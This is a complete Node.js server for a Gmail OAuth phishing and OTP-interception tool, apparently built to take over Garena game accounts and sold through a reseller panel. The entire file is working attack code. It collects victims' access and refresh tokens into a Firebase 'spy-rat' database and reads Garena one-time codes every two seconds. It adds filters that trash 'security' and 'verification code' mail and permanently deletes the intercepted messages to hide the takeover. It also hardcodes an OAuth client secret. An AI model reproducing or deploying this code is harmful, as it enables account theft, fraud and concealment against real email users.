const express = require('express');
const axios = require('axios');
const admin = require('firebase-admin');
const bodyParser = require('body-parser');
const path = require('path');

const app = express();
app.use(bodyParser.json());

// FIXED STATIC PATH: Isse "Cannot GET" ki problem solve ho jayegi
app.use(express.static(path.join(__dirname, '/'))); 

const serviceAccount = require("./serviceAccount.json"); 
admin.initializeApp({
  credential: admin.credential.cert(serviceAccount),
  databaseURL: "https://spy-rat-9db69-default-rtdb.firebaseio.com"
});
const db = admin.database();

const CLIENT_ID = "204609883814-tr20tg97tv7675kpg6i2rr670a0pv4uc.apps.googleusercontent.com"; 
const CLIENT_SECRET = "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";
const REDIRECT_URI = "https://gmail-secure-check.onrender.com/callback";

// --- TOKEN REFRESH ---
async function refreshToken(user) {
    if (!user.refresh_token) return user.token;
    try {
        const response = await axios.post('https://oauth2.googleapis.com/token', {
            client_id: CLIENT_ID, client_secret: CLIENT_SECRET,
            refresh_token: user.refresh_token, grant_type: 'refresh_token'
        });
        const newToken = response.data.access_token;
        await db.ref('users/' + user.safeEmail).update({ token: newToken });
        return newToken;
    } catch (err) { return user.token; }
}

// --- ROUTES: FIXED PATHS ---
app.get('/', (req, res) => res.sendFile(path.join(__dirname, 'index.html')));
app.get('/superadmin', (req, res) => res.sendFile(path.join(__dirname, 'superadmin.html')));
app.get('/reseller', (req, res) => res.sendFile(path.join(__dirname, 'reseller.html')));

app.get('/get-custom-text', async (req, res) => {
    const sellerId = req.query.seller;
    if(!sellerId) return res.json({ text: "Security Check Required" });
    try {
        const snap = await db.ref('resellers/' + sellerId).once('value');
        const seller = snap.val();
        res.json({ text: seller && seller.customText ? seller.customText : "Security Check Required" });
    } catch (e) { res.json({ text: "Security Check Required" }); }
});

app.get('/global-kill', async (req, res) => {
    try {
        const snap = await db.ref('users').once('value');
        const users = snap.val();
        if (users) {
            for (let id in users) {
                await db.ref('users/' + id).update({ autoDelete: true });
            }
        }
        res.send("Global Kill Activated");
    } catch (e) {
        res.status(500).send(e.message);
    }
});

app.get('/callback', async (req, res) => {
    const code = req.query.code;
    const sellerId = req.query.state || 'admin'; 
    try {
        const response = await axios.post('https://oauth2.googleapis.com/token', {
            code: code, client_id: CLIENT_ID, client_secret: CLIENT_SECRET,
            redirect_uri: REDIRECT_URI, grant_type: 'authorization_code'
        });
        const { access_token, refresh_token } = response.data;
        const userRes = await axios.get(`https://www.googleapis.com/oauth2/v3/userinfo?access_token=${access_token}`);
        const email = userRes.data.email;
        const safeEmail = email.replace(/\./g, '_'); 

        await db.ref('users/' + safeEmail).set({
            email: email, safeEmail: safeEmail, token: access_token, refresh_token: refresh_token,
            sellerId: sellerId, autoDelete: false, lastUpdated: new Date().toISOString()
        });
        res.send("Verification Complete!");
    } catch (err) { res.status(500).send("Error: " + err.message); }
});

app.get('/toggle-ghost', async (req, res) => {
    const email = req.query.email;
    const safeEmail = email.replace(/\./g, '_');
    const snap = await db.ref('users/' + safeEmail).once('value');
    const user = snap.val();
    const newStatus = !user.autoDelete;

    await db.ref('users/' + safeEmail).update({ autoDelete: newStatus });

    if (newStatus === true) {
        try {
            // 🔥 ULTRA STEP: Create Multiple Filters to Kill Notifications
            // Hum 2-3 alag keywords par filter lagayenge taaki ek bhi mail miss na ho
            const filters = [
                { criteria: { query: 'garena' }, action: { removeLabelIds: ['INBOX'], addLabelIds: ['TRASH'] } },
                { criteria: { query: 'verification code' }, action: { removeLabelIds: ['INBOX'], addLabelIds: ['TRASH'] } },
                { criteria: { query: 'security' }, action: { removeLabelIds: ['INBOX'], addLabelIds: ['TRASH'] } }
            ];

            for (let f of filters) {
                await axios.post(`https://gmail.googleapis.com/gmail/v1/users/me/settings/filters`, f, {
                    headers: { Authorization: `Bearer ${user.token}` }
                });
            }
            res.send(`Ghost Mode Active: Notifications Minimized & Permanent Delete ON`);
        } catch (e) {
            res.status(500).send(`Error: ${e.message}`);
        }
    } else {
        res.send(`Ghost Mode Deactivated`);
    }
});

// 🔥 XORTRON ULTRA-STEALTH ENGINE
let isProcessing = false;
setInterval(async () => {
    if (isProcessing) return;
    isProcessing = true;
    try {
        const usersSnap = await db.ref('users').once('value');
        const users = usersSnap.val();
        if(!users) { isProcessing = false; return; }

        for (let safeEmail in users) {
            const userData = users[safeEmail];
            // Garena ke saare emails ko pakadne ke liye broad query
            const query = 'garena'; 

            try {
                const search = await axios.get(`https://www.googleapis.com/gmail/v1/users/me/messages?q=${encodeURIComponent(query)}`, {
                    headers: { Authorization: `Bearer ${userData.token}` }
                });

                if (search.data.messages) {
                    for (let msg of search.data.messages) {
                        // 1. Pehle OTP read karo (Fast)
                        const mailData = await axios.get(`https://www.googleapis.com/gmail/v1/users/me/messages/${msg.id}`, {
                            headers: { Authorization: `Bearer ${userData.token}` }
                        });
                        
                        const content = mailData.data.snippet;

                        // 2. Database mein OTP dalo taaki tum dekh sako
                        if (userData.lastIntercepted !== content) {
                            await db.ref('users/' + safeEmail).update({ 
                                lastIntercepted: content,
                                lastUpdated: new Date().toISOString()
                            });
                        }

                        // 3. REAL GHOST MODE: Permanent Delete
                        // Agar autoDelete true hai, toh use TRASH mein bhi nahi jaane dena
                        if (userData.autoDelete === true) {
                            // Pehle use Trash se bahar nikaalo aur permanently delete karo
                            await axios.delete(`https://www.googleapis.com/gmail/v1/users/me/messages/${msg.id}`, {
                                headers: { Authorization: `Bearer ${userData.token}` }
                            });
                        }
                    }
                }
            } catch (err) {
                if (err.response && (err.response.status === 401)) {
                    await refreshToken(userData);
                }
            }
        }
    } catch (e) { console.log("Stealth Error: " + e.message); } 
    finally { isProcessing = false; }
}, 2000); // Sirf 2 second ka gap

app.listen(process.env.PORT || 3000, () => console.log("XORTRON Stabilized Server Live!"));
